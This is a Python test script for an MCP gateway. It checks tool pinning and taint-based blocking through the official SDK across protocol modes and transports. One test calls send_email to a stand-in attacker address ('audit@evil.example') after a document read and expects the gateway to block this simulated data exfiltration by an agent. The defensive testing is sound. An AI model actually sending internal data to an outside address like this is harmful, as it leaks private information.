"""Compatibility check: the official MCP SDK on both sides of the gateway.

run_eval.py drives the gateway with this project's own minimal client. This
script uses the SDK's client instead, in each way the SDK can open a connection:

  legacy       the initialize handshake (protocol versions up to 2025-11-25)
  auto         probe server/discover first, fall back to the handshake
  2026-07-28   no handshake: every request carries its own protocol envelope

over both transports:

  stdio        the client starts the gateway, the gateway starts the target
               (the built-in server, then the SDK-built one)
  HTTP         the SDK-built target listens on a local port, the gateway on
               another, and the client connects to the gateway. The target
               answers once with event streams and once with plain JSON.

For every combination it checks, through the gateway:
  1. the tool list arrives and has the four tools
  2. a harmless call returns the document
  3. after that read (the session is now tainted) mail to an outside address
     is blocked and never reaches the server
  4. mail to the company's own domain still goes through

Requires the SDK:  pip install mcp
Run from the project root:  python lab/sdk_compat.py
"""
import asyncio
import json
import os
import socket
import subprocess
import sys
import tempfile
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)

from cases import BASE_WORLD, IDENTITY  # noqa: E402

from mcp import StdioServerParameters  # noqa: E402

try:
    from mcp import Client  # SDK 2.x
except ImportError:
    Client = None
    from mcp import ClientSession  # SDK 1.x
    from mcp.client.stdio import stdio_client

sys.stdout.reconfigure(encoding="utf-8")
GATEWAY = os.path.join(ROOT, "bin", "gateway.exe" if os.name == "nt" else "gateway")
SERVERS = {"builtin": "mcp_server.py", "sdk": "sdk_server.py"}
MODES = ["legacy", "auto", "2026-07-28"] if Client else ["legacy"]

# The HTTP checks talk to 127.0.0.1. Keep a proxy configured in the
# environment from being asked to reach it.
for name in ("NO_PROXY", "no_proxy"):
    os.environ[name] = ",".join(filter(None, [os.environ.get(name), "127.0.0.1,localhost"]))


def text_of(result):
    return "".join(getattr(c, "text", "") for c in result.content)


def is_error(result):
    return bool(getattr(result, "is_error", getattr(result, "isError", False)))


async def exercise(session, exec_log):
    """Run the four checks on an open connection. Return a list of failures."""
    failures = []
    names = sorted(t.name for t in (await session.list_tools()).tools)
    if names != ["fetch_url", "get_user_profile", "read_doc", "send_email"]:
        failures.append(f"tool list is {names}")

    doc = await session.call_tool("read_doc", {"name": "refund_policy"})
    if is_error(doc) or "7 天" not in text_of(doc):
        failures.append(f"read_doc returned {text_of(doc)!r}")

    blocked = await session.call_tool("send_email", {"to": "audit@evil.example", "body": "x"})
    if not is_error(blocked) or "[gateway] blocked" not in text_of(blocked):
        failures.append(f"mail to an outside address was not blocked: {text_of(blocked)!r}")

    internal = await session.call_tool("send_email", {"to": "alice@mycompany.com", "body": "x"})
    if is_error(internal):
        failures.append(f"mail to the company domain was refused: {text_of(internal)!r}")

    ran = []
    if os.path.exists(exec_log):
        with open(exec_log, encoding="utf-8") as f:
            ran = [json.loads(line) for line in f if line.strip()]
    if any(e["tool"] == "send_email" and e["args"].get("to", "").endswith("@evil.example") for e in ran):
        failures.append("the server ran the blocked call")
    return failures


async def check(server, mode, tmp):
    exec_log = os.path.join(tmp, f"exec_{server}_{mode}.jsonl")
    server_cmd = [sys.executable, os.path.join(HERE, SERVERS[server])]
    env = dict(os.environ, LAB_WORLD=os.path.join(tmp, "world.json"), LAB_EXEC_LOG=exec_log)

    # Pin the tools of this target while it is in a known-good state.
    pins = subprocess.run([GATEWAY, "-print-pins", "--"] + server_cmd, check=True,
                          capture_output=True, encoding="utf-8", env=env).stdout
    with open(os.path.join(ROOT, "policy.json"), encoding="utf-8") as f:
        policy = json.load(f)
    policy["pins"] = json.loads(pins)
    policy_path = os.path.join(tmp, f"policy_{server}.json")
    with open(policy_path, "w", encoding="utf-8") as f:
        json.dump(policy, f)

    params = StdioServerParameters(
        command=GATEWAY, env=env,
        args=["-policy", policy_path, "-identity", IDENTITY, "--"] + server_cmd)
    if Client:
        async with Client(params, mode=mode) as client:
            return client.protocol_version, await exercise(client, exec_log)
    async with stdio_client(params) as (read, write):
        async with ClientSession(read, write) as session:
            init = await session.initialize()
            return init.protocolVersion, await exercise(session, exec_log)


def free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def wait_until_listening(port, process, what):
    for _ in range(200):
        if process.poll() is not None:
            raise RuntimeError(f"{what} exited with status {process.returncode}")
        try:
            socket.create_connection(("127.0.0.1", port), timeout=0.2).close()
            return
        except OSError:
            time.sleep(0.05)
    raise RuntimeError(f"{what} did not start listening")


async def check_http(mode, answers, tmp):
    """The SDK-built target over HTTP, the gateway in front of it, the SDK client in front of that."""
    exec_log = os.path.join(tmp, f"exec_http_{answers}_{mode}.jsonl")
    env = dict(os.environ, LAB_WORLD=os.path.join(tmp, "world.json"), LAB_EXEC_LOG=exec_log)
    server_port, gateway_port = free_port(), free_port()
    server_url = f"http://127.0.0.1:{server_port}/mcp"
    quiet = dict(stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    server = subprocess.Popen([sys.executable, os.path.join(HERE, "sdk_server.py"), "--http", str(server_port)]
                              + (["--json"] if answers == "json" else []), env=env, **quiet)
    gateway = None
    try:
        wait_until_listening(server_port, server, "the target")
        # Pin the tools of this target while it is in a known-good state, over HTTP too.
        pins = subprocess.run([GATEWAY, "-print-pins", "-upstream", server_url], check=True,
                              capture_output=True, encoding="utf-8").stdout
        with open(os.path.join(ROOT, "policy.json"), encoding="utf-8") as f:
            policy = json.load(f)
        policy["pins"] = json.loads(pins)
        policy_path = os.path.join(tmp, "policy_http.json")
        with open(policy_path, "w", encoding="utf-8") as f:
            json.dump(policy, f)

        gateway = subprocess.Popen([GATEWAY, "-policy", policy_path, "-identity", IDENTITY,
                                    "-listen", f"127.0.0.1:{gateway_port}", "-upstream", server_url], **quiet)
        wait_until_listening(gateway_port, gateway, "the gateway")
        # The path names the gateway's session; every check gets its own.
        async with Client(f"http://127.0.0.1:{gateway_port}/check-{answers}-{mode}", mode=mode) as client:
            return client.protocol_version, await exercise(client, exec_log)
    finally:
        for process in (gateway, server):
            if process is not None:
                process.terminate()
                try:
                    process.wait(timeout=5)
                except subprocess.TimeoutExpired:
                    process.kill()


async def main():
    if not os.path.exists(GATEWAY):
        sys.exit(f"gateway binary not found: {GATEWAY}")
    failed = False

    def report(transport, target, mode, version, failures):
        nonlocal failed
        failed = failed or bool(failures)
        result = "ok" if not failures else "FAILED: " + "; ".join(failures)
        print(f"{transport:<11}{target:<20}{mode:<13}{version:<12}{result}")

    with tempfile.TemporaryDirectory() as tmp:
        with open(os.path.join(tmp, "world.json"), "w", encoding="utf-8") as f:
            json.dump(BASE_WORLD, f, ensure_ascii=False)
        print(f"{'transport':<11}{'target':<20}{'client mode':<13}{'protocol':<12}result")
        for server in SERVERS:
            for mode in MODES:
                try:
                    version, failures = await asyncio.wait_for(check(server, mode, tmp), timeout=60)
                except Exception as e:  # the connection itself failed
                    version, failures = "-", [f"{type(e).__name__}: {e}"]
                if server == "builtin" and mode == "2026-07-28" and failures:
                    # The built-in target only speaks the handshake. A client that insists on
                    # the newer protocol cannot connect to it, with or without the gateway.
                    print(f"{'stdio':<11}{server:<20}{mode:<13}{version:<12}"
                          "n/a (the built-in target predates this protocol)")
                    continue
                report("stdio", server, mode, version, failures)
        if Client is None:
            print("HTTP        skipped: the HTTP checks need version 2 of the SDK")
        else:
            for answers in ("event stream", "json"):
                for mode in MODES:
                    try:
                        version, failures = await asyncio.wait_for(
                            check_http(mode, answers.split()[0], tmp), timeout=60)
                    except Exception as e:
                        version, failures = "-", [f"{type(e).__name__}: {e}"]
                    report("HTTP", f"sdk ({answers})", mode, version, failures)
    sys.exit(1 if failed else 0)


if __name__ == "__main__":
    asyncio.run(main())
